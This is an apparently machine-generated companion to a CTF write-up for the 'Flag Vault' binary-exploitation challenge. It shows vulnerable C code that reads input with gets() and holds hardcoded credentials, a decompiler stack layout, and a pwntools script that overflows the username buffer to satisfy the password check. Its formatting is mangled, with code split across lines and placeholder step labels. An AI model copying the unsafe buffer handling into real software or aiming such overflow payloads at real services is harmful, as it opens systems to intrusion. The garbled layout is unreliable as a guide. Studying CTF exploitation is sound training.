# Flag Vault

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A1F4C0AD035BCE13`
> Repository: url/www-ztz0-com-cd411bb0cc
> Original path: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/flag-vault
> Source: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/flag-vault
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Flag Vault.

## Concept

Reproduce the documented solution for Flag Vault and recover the flag.

## Objective

Reproduce the documented solution for Flag Vault and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** void
 login
(){

	char
 password[
100
] 
=
 ""
;

	char
 username[
100
] 
=
 ""
;

	printf(
"Username: "
)
;

	gets(username)
;

	// If I disable the password, nobody will get in.

	//printf("Password: ");

	//gets(password);

	if
(
!
strcmp(username
,
 "bytereaper"
)
 &&
 !
strcmp(password
,
 "5up3rP4zz123Byte"
)
){

		print_flag()
;

	}

	else
{

		printf(
"Wrong password! No flag for you."
)
;

	}

}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** char
 s1[
8
];
 // [rsp+0h] [rbp-E0h] BYREF

__int64 v2;
 // [rsp+8h] [rbp-D8h]

__int64 v3;
 // [rsp+10h] [rbp-D0h]

__int64 v4;
 // [rsp+18h] [rbp-C8h]

__int64 v5;
 // [rsp+20h] [rbp-C0h]

__int64 v6;
 // [rsp+28h] [rbp-B8h]

__int64 v7;
 // [rsp+30h] [rbp-B0h]

__int64 v8;
 // [rsp+38h] [rbp-A8h]

__int64 v9;
 // [rsp+40h] [rbp-A0h]

__int64 v10;
 // [rsp+48h] [rbp-98h]

__int64 v11;
 // [rsp+50h] [rbp-90h]

__int64 v12;
 // [rsp+58h] [rbp-88h]

int
 v13;
 // [rsp+60h] [rbp-80h]

char
 v14[
8
];
 // [rsp+70h] [rbp-70h] BYREF

__int64 v15;
 // [rsp+78h] [rbp-68h]

__int64 v16;
 // [rsp+80h] [rbp-60h]

__int64 v17;
 // [rsp+88h] [rbp-58h]

__int64 v18;
 // [rsp+90h] [rbp-50h]

__int64 v19;
 // [rsp+98h] [rbp-48h]

__int64 v20;
 // [rsp+A0h] [rbp-40h]

__int64 v21;
 // [rsp+A8h] [rbp-38h]

__int64 v22;
 // [rsp+B0h] [rbp-30h]

__int64 v23;
 // [rsp+B8h] [rbp-28h]

__int64 v24;
 // [rsp+C0h] [rbp-20h]

__int64 v25;
 // [rsp+C8h] [rbp-18h]

int
 v26;
 // [rsp+D0h] [rbp-10h]

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
from
 pwn 
import
 *

binary 
=
 './pwn1'

context
.
log_level 
=
 'debug'

context
.
binary 
=
 binary

e 
=
 ELF
(binary)

r 
=
 process
(binary)

# r = remote('{target_ip}', 1337)

r
.
sendlineafter
(
b
'Username: '
, 
flat
([

    b
'bytereaper'
.
ljust
(
112
, 
b
'\x00'
),

    b
'5up3rP4zz123Byte\x00'

]))

r
.
interactive
()
```

## Source

- Repository: `url/www-ztz0-com-cd411bb0cc`
- Path: `https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/flag-vault`
- Commit: ``
- URL: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/flag-vault
- Source: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/flag-vault/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
